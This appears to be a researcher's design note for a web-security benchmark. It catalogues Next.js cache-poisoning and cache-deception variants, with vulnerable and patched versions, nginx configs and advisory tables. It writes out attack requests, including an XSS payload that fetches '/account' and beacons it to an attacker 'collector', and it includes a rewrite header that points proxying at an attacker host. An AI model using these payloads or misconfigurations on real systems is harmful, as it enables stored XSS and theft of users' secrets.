# Next.js (App Router) cache poisoning and web cache deception: variants for Webench

Researched 2026-12-06. Latest stable Next.js at time of writing: **16.5.0** (released 2026-12-02, per the GitHub releases API).

Scope: realistic cache poisoning (CP) and web cache deception (WCD) variants for an App Router / RSC app with nginx or Varnish in front, which ones reproduce in Docker Compose with pinned versions, what the patched Twin changes, and how the Victim bot's secret reaches the attacker's collector.

**Evidence labels used below**

- **[lab]**: I reproduced it locally against `next start` on 127.0.0.1, with no proxy in front, on the versions named. The lab is described under "Lab evidence".
- **[src]**: read in the Next.js / nginx / Varnish source at the tag named.
- **[adv]**: taken from a GitHub Security Advisory or Vercel changelog only.
- **[unverified]**: inferred and not executed. Every proxy-side (nginx/Varnish) behaviour below is [src]/[docs], not [lab]: I did not pull proxy images.

---

## TL;DR: recommended variants

| # | Variant | Kind | Can deliver a secret? | Vulnerable target | Twin | Proxy |
|---|---|---|---|---|---|---|
| **P1** | Header-mirroring middleware + RSC/HTML type confusion ("Re:CACHE" chain) | CP → stored XSS | **Yes** | `next@16.5.0` (also 16.2.x), app middleware `NextResponse.next({ headers: request.headers })`, a page that renders a query param | Middleware forwards headers to the app (`NextResponse.next({ request: { headers } })`) | `nginx:1.30.8-alpine` with `proxy_ignore_headers Vary` (Vary-agnostic, like Cloudflare) |
| **P2** | Rewrite destination hostname from an unkeyed header (**CVE-2026-64645**) | CP → attacker HTML served from the target origin | **Yes** | `next@16.2.10` + `rewrites()` with a `has` header capture in the hostname | `next@16.2.11` (or constrain the capture to `[a-z0-9-]+`) | `nginx:1.30.8-alpine` with default proxy_cache (honours upstream `Cache-Control`) |
| **P3** | Optional catch-all route + extension-based cache rule | WCD | **Yes** | `next@16.5.0`, `app/settings/[[...tab]]/page.jsx` reads cookies | No catch-all (or `notFound()` for unknown tabs), or cache rule honours `Cache-Control: private` | nginx `location ~* \.(css|js|png)$` with `proxy_ignore_headers Cache-Control Set-Cookie` |
| **P4** | Over-broad caching of `?_rsc=` soft-navigation payloads | WCD-like leak | Yes (weaker: the attacker waits for the victim's own navigation) | `next@16.5.0` dynamic page with secret; proxy rule caches `_rsc` requests ignoring `Cache-Control` | Proxy honours `private, no-store` on RSC responses | nginx |
| P5 | RSC payload served at the canonical URL (CVE-2025-49005, CVE-2026-44576, CVE-2026-44582, unvalidated `RSC: 1` ≤16.2.x) | CP → DoS | **No** (page shows `text/x-component` text) | e.g. `next@15.3.2` | `next@15.3.3` | vanilla nginx (15.3.2 sends no `Vary`) |
| P6 | Pages Router `x-now-route-matches` (**CVE-2024-46982**). Adjacent: this is Pages Router, not App Router | CP → stored XSS | Yes (needs a 1 s re-poison loop) | `next@14.2.9` | `next@14.2.10` | nginx honouring `s-maxage=1` |

For a secret-delivery oracle, **P1, P2 and P3 are the strongest**. P1 and P2 are poisoning, P3 is deception, and all three are confirmed in the lab on the Next.js side. P5-type framework bugs produce only DoS (a broken page). They cannot satisfy "secret reaches collector" unless chained, and P1 is that chain.

---

## 1. Background: how App Router responses vary and what caches see

### 1.1 Request inputs that change an App Router response

- Headers: `RSC`, `Next-Router-State-Tree`, `Next-Router-Prefetch` (values `1`..`4` in 16.5.0), `Next-Router-Segment-Prefetch`, `Next-Url` (interception routes), plus `Next-HMR-Refresh` in dev. Defined as `FLIGHT_HEADERS` in `packages/next/src/client/components/app-router-headers.ts` [src v16.5.0].
  https://github.com/vercel/next.js/blob/v16.5.0/packages/next/src/client/components/app-router-headers.ts
- Query: `_rsc` (`NEXT_RSC_UNION_QUERY`), a cache-busting value. The client computes it from the header values above. Since the CVE-2026-44582 fix it is the **SHA-256 of `prefetch,segmentPrefetch,stateTree,nextUrl` truncated to 96 bits, base64url**. The legacy 5-char `hexHash` form is still accepted as a fallback [src].
  https://github.com/vercel/next.js/blob/v16.5.0/packages/next/src/shared/lib/router/utils/cache-busting-search-param.ts
  The value is deterministic and keyless (no secret or nonce). Anyone who knows the header values can compute it. This matters for P4.

### 1.2 `Vary`

`setVaryHeader()` in `base-server.ts` appends `Vary: rsc, next-router-state-tree, next-router-prefetch, next-router-segment-prefetch` for every app path or RSC request, and adds `next-url` for interception routes [src v15.3.3+, v15.5.29, v16.5.0]. **In 15.3.0–15.3.2 the base `Vary` was missing.** Only `Next-URL` was ever added, on the stated assumption that `_rsc` was enough. That omission is CVE-2025-49005 [src diff v15.3.2 → v15.3.3].
https://github.com/vercel/next.js/blob/v15.3.3/packages/next/src/server/base-server.ts

Observed on 16.2.4 and 16.5.0 [lab]: `Vary: rsc, next-router-state-tree, next-router-prefetch, next-router-segment-prefetch, Accept-Encoding`.

### 1.3 `_rsc` validation (the "307 to the right hash" defence)

`base-server.ts` checks the `_rsc` value against the request headers when `experimental.validateRSCRequestHeaders` is on. On a mismatch it answers **307** to the URL with the correct `_rsc` [src]. The default changed over time [src, `config-shared.ts`]:

| Version | `validateRSCRequestHeaders` default |
|---|---|
| 15.5.x (incl. 15.5.29), 16.0.0–16.2.x | `!!(process.env.__NEXT_TEST_MODE || !isStableBuild())`, i.e. **off in stable releases** |
| **16.3.0+** (16.4.x, 16.5.0) | `true` |

Lab confirmation:

- 16.2.4 and 16.2.10: `GET /dyn` with `RSC: 1` and no `_rsc` → `200 text/x-component` [lab].
- 16.5.0: the same request → `307 Location: /dyn?...&_rsc` [lab].
- 16.5.0: with **no** router headers the expected hash is the empty string, so `?_rsc=` (empty) plus `RSC: 1` is accepted → 200 RSC [lab]. So the attacker can always reach an RSC response, but on 16.3.0+ only at a URL that carries `_rsc`. The canonical URL is safe.

The Next.js docs say the same: CDNs must keep `_rsc` in the cache key, and the server 307s on a wrong value unless `validateRSCRequestHeaders: false`.
https://nextjs.org/docs/app/guides/cdn-caching (lastUpdated 2026-08-25)

### 1.4 `Cache-Control` by route type

From the docs and confirmed in the lab on 16.2.4 and 16.5.0:

- static: `s-maxage=31536000`
- ISR: `s-maxage=<revalidate>, stale-while-revalidate=<expire-revalidate>`; observed `s-maxage=60, stale-while-revalidate=31535940`
- dynamic: `private, no-cache, no-store, max-age=0, must-revalidate`

https://nextjs.org/docs/app/guides/cdn-caching

**Consequence:** any page that holds a per-user secret (it reads `cookies()`/`headers()`) is dynamic and marked `private, no-store`. A deception lab therefore needs a proxy rule that **overrides** `Cache-Control`. This is the realistic misconfiguration to model ("cache all `.css`/`.js` for 1h regardless of origin headers", or nginx micro-caching).

### 1.5 Proxy semantics

- **nginx** [docs + src]:
  - Default key `$scheme$proxy_host$request_uri`, which includes the query string.
  - Honours `Vary` since 1.7.7: it caches per variant and skips `Vary: *`. `proxy_ignore_headers Vary` disables this.
  - Does not cache responses with `Set-Cookie`.
  - `X-Accel-Expires` from upstream takes priority over everything.
  - `Cache-Control` `no-cache`/`no-store`/`private` → not cached. `s-maxage=` is honoured, then `max-age=` (`ngx_http_upstream_process_cache_control`).

  https://nginx.org/en/docs/http/ngx_http_proxy_module.html, https://github.com/nginx/nginx/blob/master/src/http/ngx_http_upstream.c
- **Varnish** builtin VCL [src master]:
  - Requests with `Authorization` or `Cookie` → pass.
  - Hash = `req.url` + `Host`.
  - Responses with `Set-Cookie`, `Cache-Control: no-cache|no-store|private`, `Surrogate-Control: no-store`, or `Vary: *` → uncacheable. Honours `Vary`.

  https://github.com/varnishcache/varnish-cache/blob/master/bin/varnishd/builtin.vcl
- Varnish, like nginx, honours `Vary` by default. To emulate Cloudflare-style Vary-agnostic caching (the CDN behaviour behind most real RSC poisoning reports), use nginx `proxy_ignore_headers Vary;` or Varnish `unset beresp.http.Vary;` in `vcl_backend_response`. zhero's research documents that Cloudflare ignores `Vary` except for `Accept-Encoding`/images, that CloudFront strips non-standard `Vary` values, and that Akamai removes `Vary` on several products:
  https://zhero-web-sec.github.io/research-and-things/nextjs-and-cache-poisoning-a-quest-for-the-black-hole

---

## 2. Variants

### P1: Header-mirroring middleware + RSC type confusion → cached stored XSS (recommended)

**Origin.** Allam Rachid "zhero" & Allam Yasser "inzo_", *Re:CACHE: Excessive reflection, type confusion, and 0-click SXSS on Next.js* (June 2026). A five-figure bounty. Not reported to Vercel and no CVE, because the authors judged that a framework fix was not possible.
https://zhero-web-sec.github.io/research-and-things/re-cache-excessive-reflection-type-confusion-and-0-click-sxss-on-nextjs

**Mechanism**

1. The app's middleware/proxy passes request headers as **response** headers: `NextResponse.next({ headers: request.headers })`. This is a known mistake. It is the same precondition as CVE-2025-57822 (GHSA-4342-x723-ch2f, the SSRF that was fixed in 14.2.32/15.4.7). The SSRF part was fixed. **The reflection itself still happens on 16.5.0** [lab]. The correct API is `NextResponse.next({ request: { headers } })`.
   The zhero article quotes only framework code (the `router-server.ts` header loop and the `send-payload.ts` "set Content-Type only if absent" check) and never shows the target's middleware. That the trigger is app-level middleware misuse is my inference from CVE-2025-57822. It is consistent with the lab [unverified for their target].
2. So the attacker controls response headers on the target origin, including `Content-Type`, `Refresh`, `Cache-Control` and `X-Accel-Expires`. All four were mirrored on 16.2.4 and 16.5.0 [lab]. A mirrored `Cache-Control` *replaces* Next's `private, no-store` on a dynamic page [lab].
3. RSC payloads are not HTML-escaped, because they are meant to be `text/x-component`. Two reflection paths:
   - On ≤16.2.x every dynamic page reflects the query string in the segment key: `__PAGE__?{"q":"<img src=x onerror=...>"}` [lab 16.2.4, 16.2.10].
   - On 16.5.0 the segment key no longer carries search params, but any page that **renders** a query param puts it raw into the payload. Observed: `["$","p",null,{"id":"dyn","children":["dyn q=","<img src=x>"]}]` [lab].
4. Attacker sends `RSC: 1` + `Content-Type: text/html` → the RSC payload is served as `text/html` → XSS if a cache returns it to a normal browser request.

**Attack**

The "clean URL" the Victim fetches is `/`.

```
# Stage 1 – poison the payload URL (16.3.0+ needs `_rsc=`; ≤16.2.x does not)
GET /search?q=<img src=x onerror="fetch('/account').then(r=>r.text()).then(t=>navigator.sendBeacon('http://collector/c',t))">&_rsc= HTTP/1.1
RSC: 1
Content-Type: text/html
X-Accel-Expires: 600

# Stage 2 – poison the clean URL with a Refresh to the stage-1 URL
GET / HTTP/1.1
Refresh: 0; url=/search?q=...&_rsc=
X-Accel-Expires: 600
```

`Refresh` instead of `Location` keeps the cached response a 200, which caches store more readily (zhero). Stage 2 on a static `/` was verified on 16.5.0: the response carries `refresh:` and `x-accel-expires:` plus Next's own `Cache-Control: s-maxage=31536000` [lab].

**Victim → secret**

1. The Victim bot (logged in, with a session cookie) opens `http://target/`.
2. The cache returns the poisoned `/` with `Refresh`, and Chrome follows it to `/search?...&_rsc=`.
3. The cache returns the stage-1 entry: an RSC body labelled `text/html`. The `<img onerror>` runs **on the target origin**.
4. The script does `fetch('/account')` with the Victim's cookies, or reads `document.cookie` if the secret is non-HttpOnly, and beacons the secret to the attacker's collector.

**Proxy requirements in Docker Compose**

- nginx must not separate variants on `rsc`: use `proxy_ignore_headers Vary;`. Otherwise the stage-1 variant (with `rsc: 1`) never matches the victim's request (no `rsc`).
- No `Cache-Control` override is needed: the attacker supplies `X-Accel-Expires`/`Cache-Control` through the mirror.
- Keep the default key (`$scheme$proxy_host$request_uri`).
- The attacker must match the victim's `Accept-Encoding` because Next adds it to `Vary`. Only relevant if Vary is honoured; it is moot with `proxy_ignore_headers Vary`.

```nginx
proxy_cache_path /var/cache/nginx keys_zone=next:10m;
server {
  listen 80;
  location / {
    proxy_pass http://app:3000;
    proxy_cache next;
    proxy_ignore_headers Vary;   # emulate a Vary-agnostic CDN
  }
}
```

[unverified: nginx end-to-end not executed]

**Pins**

- Vulnerable target: `next@16.5.0`. 16.2.10 also works, and there no `_rsc=` is needed.
- Proxy: `nginx:1.30.8-alpine`.
- `node:24.23.0-alpine` base for the app image (current Node 24 Alpine tag on Docker Hub) [unverified that 16.5.0 builds on it; the lab ran Node 26.10].

**Twin**

Replace the middleware body with `NextResponse.next({ request: { headers: new Headers(request.headers) } })`, or drop the header passing entirely.

- Then `Content-Type`/`Refresh`/`X-Accel-Expires` are no longer attacker-controlled.
- With `proxy_ignore_headers Vary` still present, an attacker can still cache an RSC payload under a URL, but it is served as `text/x-component` (DoS at most, no script execution), and only when the response is cacheable.
- Optional second hardening: remove `proxy_ignore_headers Vary`. Keep the Twin to a single change if the benchmark wants one diff.

---

### P2: `rewrites()` destination hostname from an unkeyed header (CVE-2026-64645) → attacker-served HTML on the target origin (recommended)

**Advisory.** GHSA-p9j2-gv94-2wf4 / CVE-2026-64645 (published 2026-07-21).

- Affected: `>=12.0.0 <15.5.21`, `>=16.0.0 <16.2.11`.
- Fixed: **15.5.21, 16.2.11**.
- Problem: a `rewrites()`/`redirects()` destination whose **hostname** contains a dynamic segment, from the path or a `has` capture, can be pointed at any host regardless of the configured suffix.
- Fix commit: `d3033266c6` "[16.x] Ensure exotic rewrite param values are properly encoded". It compiles hostname params with `encode: encodeURIComponent` in `prepare-destination.ts` and validates the target with `new URL()` in `proxy-request.ts` [src].

https://github.com/vercel/next.js/security/advisories/GHSA-p9j2-gv94-2wf4
https://github.com/vercel/next.js/commit/d3033266c6

**Lab app (multi-tenant landing pages)**

```js
// next.config.mjs
export default { async rewrites() { return [{
  source: '/landing',
  has: [{ type: 'header', key: 'x-tenant', value: '(?<tenant>.+)' }],
  destination: 'http://:tenant.tenants.invalid/landing',
}]}}
```

Header `x-tenant: attacker-collector.test/#` gave these results:

- **16.2.4 and 16.2.10**: `Failed to proxy http://attacker-collector.test/#.tenants.invalid/landing … getaddrinfo EAI_AGAIN attacker-collector.test`. The proxy target host is attacker-chosen [lab].
- **16.5.0**: the param is percent-encoded (`http://attacker-collector.test%2F%23.tenants.invalid/landing`) → `Invalid URL` → 500 [lab].
- Values containing `:` (a host:port) were bracketed as IPv6 on 16.2.4 and failed. In Compose, give the collector a service name and listen on port 80 (`x-tenant: collector/#`).

**Victim → secret**

1. The attacker sends `GET /landing` with `x-tenant: collector/#`.
2. Next proxies to `http://collector/`, which returns attacker HTML with `Cache-Control: public, s-maxage=600`.
3. nginx with a **default** proxy_cache config honours `s-maxage` and caches the response under `/landing`. The key ignores `x-tenant`, and Next does not add `x-tenant` to `Vary`.
4. The Victim bot opens the clean `/landing` and gets the attacker's HTML **from the target origin**.
5. The script fetches `/account` with the Victim's cookies and beacons the secret to the collector.
6. Legit traffic (no header) gets the normal `/landing` page. Add an `app/landing/page.jsx` so that unpoisoned requests return 200.

[unverified: that Next's external-rewrite proxy passes the upstream `Cache-Control` through unchanged. I could not bind port 80 locally to run the full proxied response. The nginx caching step is also not executed.]

**Pins**

- Vulnerable target: `next@16.2.10` (last vulnerable 16.2.x, [lab]).
- Twin: `next@16.2.11`.
- Proxy: `nginx:1.30.8-alpine`, stock `proxy_cache` (no ignore directives).

**Twin options**

- Upgrade to 16.2.11 (same app code). This is the cleanest "framework patch" Twin.
- Or keep the version and constrain the capture: `value: '(?<tenant>[a-z0-9-]+)'`. This is the advisory's workaround.

**Note.** The 16.2.10 Target is also vulnerable to the other ≤16.2.10 advisories in Section 4. 16.2.10 includes the 16.2.5 fixes, so CVE-2026-44576/44582/44572 are already fixed in it [lab: `RSC: 0` → HTML on 16.2.10]. Unvalidated `RSC: 1` (P5c) still applies, but it is irrelevant to P2's oracle.

---

### P3: Optional catch-all + static-extension cache rule → web cache deception (recommended)

**Next.js path handling, tested [lab, 16.2.4 and 16.5.0, `next start`].**

None of the classic WCD delimiter or normalization tricks reach a fixed route like `/account`:

- `/account;x.css`, `/account%3Bx.css`, `/account%2Fx.css`, `/account%3Fx.css`, `/account%23x.css`, `/account%00x.css`, `/account%0Ax.css`, `/account/x.css`, `/account.css`, `/_next/static/..%2F..%2Faccount` → all **404**.
- Encoded dot-segments are resolved: `/_next/static/%2e%2e/%2e%2e/account` → **200 with the secret** (WHATWG URL parsing treats `%2e%2e` as `..`).
  This does **not** work against a browser Victim, because Chrome applies the same WHATWG normalization before sending, so the request arrives as `/account` and misses a `/_next/static/` cache rule. PortSwigger's guidance is to use `..%2f`, which Next 404s.
  It would work only against a non-browser victim, or a cache placed in front of something that does not normalize. Not recommended.
- PortSwigger's WCD research does not mention Next.js:
  https://portswigger.net/research/gotta-cache-em-all (Martin Doyhenard, 2024-08-08, updated 2026-01-08).

What does work is **app routing**. With `app/settings/[[...tab]]/page.jsx` (an optional catch-all for tabbed settings, a common pattern), `/settings/x.css`, `/settings/profile/avatar.png` and so on render the settings page **with the secret**: `200 text/html`, `Cache-Control: private, no-cache, no-store…` [lab].

**Victim → secret**

1. The attacker gets the Victim bot to open `http://target/settings/wcd-<nonce>.css`, for example via a link the bot follows in the benchmark's victim flow.
2. nginx matches `location ~* \.(css|js|png|jpg|svg|woff2?)$` with `proxy_cache_valid 200 10m; proxy_ignore_headers Cache-Control Expires Set-Cookie;` and stores the Victim's HTML page.
3. The attacker then requests the same URL without cookies and reads the secret.
4. The attacker sends it to the collector.

```nginx
location ~* \.(css|js|png|jpg|svg|woff2?)$ {
  proxy_pass http://app:3000;
  proxy_cache next;
  proxy_cache_valid 200 10m;
  proxy_ignore_headers Cache-Control Expires Set-Cookie;   # "assets are always public"
}
```

[unverified end-to-end]. With Varnish, the equivalent is `if (req.url ~ "\.(css|js|png)$") { return (hash); }` in `vcl_recv`, placed **before** the builtin cookie pass, plus a forced `beresp.ttl` and `unset beresp.http.Set-Cookie`.

**Pins**

- Vulnerable target: `next@16.5.0` (version-independent).
- Proxy: `nginx:1.30.8-alpine`.

**Twin options**

Pick one; the first is the app-side fix, the second the proxy-side fix:

- Replace `[[...tab]]` with explicit routes, or call `notFound()` when `tab` is not in an allow-list. Then `/settings/x.css` → 404, which this rule does not cache, because `proxy_cache_valid 200` covers 200 only.
- Remove `Cache-Control` from `proxy_ignore_headers` in that location, so Next's `private, no-store` is honoured.

---

### P4: Over-broad caching of RSC soft-navigation responses (`?_rsc=`) → cross-user leak

**Mechanism**

- When the Victim does a client-side navigation to a dynamic page (e.g. clicking `<Link href="/account">`), the router fetches `/account?_rsc=<hash>` with `RSC: 1` and its cookies.
- The response is the RSC payload containing the secret. On 16.5.0, `/account` RSC contained `"SECRET=","VICTIMSECRET"` [lab]. It is marked `private, no-cache, no-store` [lab].
- `<hash>` is a deterministic function of non-secret router headers (Section 1.1). The attacker computes or replays it by doing the same navigation in their own browser.
- If the proxy has an "RSC payloads are cacheable" rule that ignores `Cache-Control`, the Victim's payload is stored. Example: `if ($arg__rsc) { set $rsc 1; }` → cache with `proxy_ignore_headers Cache-Control`, or a micro-cache for everything.
- The attacker then requests `GET /account?_rsc=<hash>` with the same `RSC`/`Next-Router-State-Tree` headers, which defeats `Vary` even if it is honoured, and reads the Victim's payload.

**Why it is weaker.** The attacker does not choose the URL; it relies on the Victim's normal navigation. Some might classify it as a "shared cache stores private responses" misconfiguration, not deception.

**Pins**

- Vulnerable target: `next@16.5.0`.
- Twin: the proxy honours `Cache-Control: private/no-store`, or excludes dynamic routes from the RSC cache rule.

[RSC payload content and headers: lab. Proxy step: unverified.]

---

### P5: RSC payload at the canonical URL (framework CVEs). DoS only, cannot deliver a secret

All of these make a cache serve a `text/x-component` body where browsers expect HTML. The Victim sees raw flight data, and no script runs. **They do not meet a secret-to-collector oracle on their own.** They are listed because they are the "Next.js cache-poisoning advisories" the ticket asks about, and they reproduce well.

| ID | Affected → fixed | Mechanism | Docker repro |
|---|---|---|---|
| **CVE-2025-49005** / GHSA-r2fc-ccr8-96c4 | `>=15.3.0 <15.3.3` → **15.3.3** | `Vary` omitted on App Router responses (Section 1.2). Vercel describes the trigger as a middleware redirect stripping `_rsc` (issue #79346 "Redirects drop `_rsc` & lead to dirty cache in Chrome"). Since 15.3.x has no `_rsc` validation, a direct `RSC: 1` request to a static page also returns a cacheable (`s-maxage=31536000`) RSC body with no `Vary` [src; unverified in lab]. | `next@15.3.2` + **stock** nginx (it honours Vary, but there is none). Twin `next@15.3.3`. |
| **CVE-2026-44576** / GHSA-wfc6-r584-vfw7 | `>=14.2.0 <15.5.16`, `>=16.0.0 <16.2.5` → **15.5.16 / 16.2.5** | Inconsistent `RSC` header parsing: `app-page.ts` used `Boolean(req.headers.rsc)` while routing used `=== '1'`. So `RSC: 0` (or any value) rendered RSC without being classified as RSC. Fix commit `3e247110b3` adds `isRSCRequestHeader()` (`value === '1'`). | `RSC: 0` → `200 text/x-component` on 16.2.4, HTML on 16.2.10/16.5.0 [lab]. Needs a Vary-agnostic cache. |
| **CVE-2026-44582** / GHSA-vfv6-92ff-j949 | `>=13.4.6 <15.5.16`, `>=16.0.0 <16.2.5` → **15.5.16 / 16.2.5** | Collisions in the old 5-char `_rsc` hash. Fix commit `8c96fec056` switches to truncated SHA-256 (legacy form still accepted). | Low value. With validation off (stable ≤16.2.x) no collision is needed anyway (P5c). |
| P5c (no CVE; by design) | stable ≤16.2.x and 15.5.x | `validateRSCRequestHeaders` off by default, so `RSC: 1` on the canonical URL returns RSC. zhero reported this class in 2024; Vercel's position was "CDN must honour Vary" (issue #48569). | 16.2.10 [lab]. Needs a Vary-agnostic cache. Twin: `next@16.3.0+` (validation on), or set `experimental.validateRSCRequestHeaders: true`. |
| **CVE-2026-44572** / GHSA-3g8h-86w9-wvmq | `>=12.2.0 <15.5.16`, `>=16.0.0 <16.2.5` → **15.5.16 / 16.2.5** | Client-sent `x-nextjs-data: 1` on a path where middleware redirects swaps `Location` for `x-nextjs-redirect`, giving a cached redirect without `Location`. Fix commit `ac51823b5b` sets the header only during internal resolve and adds it to the internal-header strip list. | Needs a proxy that caches 307s. DoS. |

Advisories and commits:

- https://github.com/vercel/next.js/security/advisories/GHSA-r2fc-ccr8-96c4
- https://vercel.com/changelog/cve-2025-49005
- https://github.com/vercel/next.js/issues/79346
- https://github.com/vercel/next.js/security/advisories/GHSA-wfc6-r584-vfw7
- https://github.com/vercel/next.js/security/advisories/GHSA-vfv6-92ff-j949
- https://github.com/vercel/next.js/security/advisories/GHSA-3g8h-86w9-wvmq
- Commits: https://github.com/vercel/next.js/commit/3e247110b3, https://github.com/vercel/next.js/commit/8c96fec056, https://github.com/vercel/next.js/commit/ac51823b5b

---

### P6 (adjacent, Pages Router): CVE-2024-46982 `x-now-route-matches` → JSON-as-HTML stored XSS

**Advisory.** GHSA-gp8f-8m3g-qvj9.

- Affected: `>=13.5.1 <13.5.7`, `>=14.0.0 <14.2.10`. Fixed: **13.5.7 / 14.2.10**.
- Scope: Pages Router, non-dynamic SSR routes only. The advisory says App Router is not affected.
- Write-up: zhero, *Next.js, cache, and chains: the stale elixir*.
- Follow-ups:
  - The race-condition bypass CVE-2025-32421 (GHSA-qpjv-v59x-3qc4): fixed 14.2.24 / 15.1.6 by stripping `x-now-route-matches`.
  - The 204 DoS CVE-2025-49826 (GHSA-67rr-84xm-4c7r): `>=15.0.4-canary.51 <15.1.8`, fixed 15.1.8.

Links:

- https://github.com/vercel/next.js/security/advisories/GHSA-gp8f-8m3g-qvj9
- https://zhero-web-sec.github.io/research-and-things/nextjs-cache-and-chains-the-stale-elixir
- https://vercel.com/changelog/cve-2025-32421
- https://vercel.com/changelog/cve-2025-49826

**Lab (`pages/dashboard.js` with gSSP returning `req.headers['user-agent']`)**

On **14.2.9**:

1. `GET /dashboard?__nextDataReq=1` with `x-now-route-matches: 1` and a UA of `<img src=x onerror=alert(1)>` → `application/json`, `Cache-Control: s-maxage=1, stale-while-revalidate`, `x-nextjs-cache: MISS`.
2. A subsequent `GET /dashboard` **with** `x-now-route-matches: 1` → `x-nextjs-cache: HIT`, **`Content-Type: text/html`**, body `{"pageProps":{"ua":"<img src=x onerror=alert(1)>"},"__N_SSP":true}`, `s-maxage=1`.
3. A plain `GET /dashboard` with no header was **not** served from Next's internal cache (normal HTML, `private`).

So the stored XSS needs a shared cache in front that stores the stage-2 response under `/dashboard`. That response is cacheable for 1 s, so the attacker re-poisons in a loop until the Victim bot arrives [lab for Next side; proxy unverified].

On **14.2.10**, the poisoning request → 500 [lab].

**Victim → secret.** The Victim opens `/dashboard` within the 1 s window, gets JSON labelled `text/html`, and the `<img onerror>` exfiltrates the secret.

**Pins.** Vulnerable target `next@14.2.9`, Twin `next@14.2.10`.

This is a Pages Router variant. Include it only if Webench wants a "framework CVE → stored XSS" bug and does not mind the router mismatch.

---

## 3. Variants considered and rejected (or left for later)

- **Unkeyed `X-Forwarded-Host`/`Forwarded`/`X-Original-URL` reflected by the framework.** No difference in the HTML of a dynamic page on 16.2.4 or 16.5.0 [lab]. Next itself does not reflect these. A lab must add an app-level reflection, for example a Server Component building absolute URLs from `headers().get('x-forwarded-host')`. That page is then dynamic (`private, no-store`), so the proxy must override `Cache-Control`. That is generic CP, not Next-specific. P1/P2 are better.
- **Middleware rewrite keyed on an unkeyed header/cookie** (A/B, geo, locale) to a static/ISR page. Next's own ISR cache keys on the rewritten path, so it is safe. A URL-keyed CDN mixes variants. This causes defacement or DoS but no secret, unless the rewrite target reflects attacker input. Not recommended for this oracle.
- **CVE-2026-44575 / CVE-2026-45109** (middleware bypass through `.rsc` / `.segments/…segment.rsc` URLs, fixed 15.5.16/16.2.5 and 15.5.18/16.2.6). This is an auth bypass, not a cache bug. In plain `next start` without Cache Components, `/dyn.rsc` returned 404 on 16.2.4 and 16.5.0 [lab]. In `base-server.ts` the `.rsc` normalizer is only active in `minimalMode` [src]. Not a WCD primitive here.
- **Next-internal cross-user caches** (no proxy needed, deception-like):
  - CVE-2026-94544 (GHSA-3w37-wq28-93x7): a pending `use cache` fill leaks Draft Mode content to an overlapping regular request. `>=16.3.0 <16.3.8`.
  - CVE-2026-119349 (GHSA-rhh4-g77r-r9qj): `use cache` with binary args gives identical keys and cross-user disclosure. `>=16.0.0 <=16.4.4`, fixed 16.4.5.
  - The `use cache` root-param leaks: CVE-2026-103004 / CVE-2026-119351 / CVE-2026-119790. Per the advisories, the leaked value is not attacker-controlled.

  These are interesting for a later "framework cache, no CDN" lab, but they are race-dependent or under-documented. The advisories give no exploit details. **[unverified]**.
- **CVE-2026-94484 / CVE-2026-94543** (SSG/ISR cache poisoning; a root catch-all with SSG/ISR; Pages Router SSG/ISR self-hosted). `>=15.0.0 <15.5.27`, `>=16.0.0 <16.3.8`. The advisory text is one paragraph with no mechanism [adv]. **[unverified]**, not recommended until details are public.
- **CVE-2025-57752** (GHSA-g5qg-72qw-gw5v): image optimizer cache key ignores `Cookie`/`Authorization` when optimizing images from API routes. `<14.2.31`, `15.0.0–15.4.4`, fixed 14.2.31 / 15.4.5 (PR #82114). This is a genuine Next-internal **deception-like** leak:
  1. The Victim loads `/_next/image?url=/api/avatar-private&w=64&q=75` with its cookie.
  2. The optimized result is cached in `.next/cache/images`.
  3. The attacker requests the same URL.

  The secret would have to be an image, for example a rendered PNG containing the token. Plausible as a later lab, not tested [adv only].
  https://vercel.com/changelog/cve-2025-57752
- **CVE-2026-119346** (GHSA-f3mh-rxg3-f5g2): Edge-runtime route handlers leak HttpOnly cookies in a public `x-middleware-set-cookie` response header. `15.0.0–15.5.28`, `16.0.0–16.4.4`, fixed 15.5.29 / 16.4.5. A cache rule that ignores `Set-Cookie` would store the session copy too. A possible deception amplifier [adv only].
- **CVE-2026-64648 / CVE-2026-64647**: server-side `fetch` cache confusion for requests with bodies. Fixed 15.5.21 / 16.2.11. Victim → secret is possible only if the app forwards per-user POST fetches. Contrived for this oracle [adv only].

---

## 4. Advisory index (cache-related, `vercel/next.js`)

Ranges are from the GitHub global advisory DB (`gh api /advisories/<id>`), which resolved a few `16.3.?`-style placeholders in the repository advisories.

| GHSA | CVE | Router | Affected → first patched | Class |
|---|---|---|---|---|
| GHSA-gp8f-8m3g-qvj9 | CVE-2024-46982 | Pages | 13.5.1–13.5.6, 14.0.0–14.2.9 → 13.5.7 / 14.2.10 | CP (SSR cached as SSG) |
| GHSA-qpjv-v59x-3qc4 | CVE-2025-32421 | Pages | <14.2.24, 15.0.0–15.1.5 → 14.2.24 / 15.1.6 | CP (race) |
| GHSA-67rr-84xm-4c7r | CVE-2025-49826 | both (ISR/SSR) | 15.0.4-canary.51–15.1.7 → 15.1.8 | CP → DoS (204) |
| GHSA-r2fc-ccr8-96c4 | CVE-2025-49005 | App | 15.3.0–15.3.2 → 15.3.3 | CP → DoS (missing Vary) |
| GHSA-g5qg-72qw-gw5v | CVE-2025-57752 | both | <14.2.31, 15.0.0–15.4.4 → 14.2.31 / 15.4.5 | cache key confusion (image) |
| GHSA-4342-x723-ch2f | CVE-2025-57822 | both | <14.2.32, <15.4.7 → 14.2.32 / 15.4.7 | SSRF (P1 precondition) |
| GHSA-wfc6-r584-vfw7 | CVE-2026-44576 | App | 14.2.0–15.5.15, 16.0.0–16.2.4 → 15.5.16 / 16.2.5 | CP (RSC at canonical URL) |
| GHSA-vfv6-92ff-j949 | CVE-2026-44582 | App | 13.4.6–15.5.15, 16.0.0–16.2.4 → 15.5.16 / 16.2.5 | CP (`_rsc` collision) |
| GHSA-3g8h-86w9-wvmq | CVE-2026-44572 | both | 12.2.0–15.5.15, 16.0.0–16.2.4 → 15.5.16 / 16.2.5 | CP → DoS (redirect) |
| GHSA-p9j2-gv94-2wf4 | CVE-2026-64645 | both | 12.0.0–15.5.20, 16.0.0–16.2.10 → 15.5.21 / 16.2.11 | SSRF / CP primitive (P2) |
| GHSA-68g3-v927-f742 | CVE-2026-64648 | App | 13.0.0–15.5.20, 16.0.0–16.2.10 → 15.5.21 / 16.2.11 | fetch cache confusion |
| GHSA-4633-3j49-mh5q | CVE-2026-64647 | App | 13.0.0–15.5.20, 16.0.0–16.2.10 → 15.5.21 / 16.2.11 | fetch cache confusion |
| GHSA-mcj8-r9mp-w47p | CVE-2026-94484 | ? | 15.0.0–15.5.26, 16.0.0–16.3.7 → 15.5.27 / 16.3.8 | CP (SSG/ISR) |
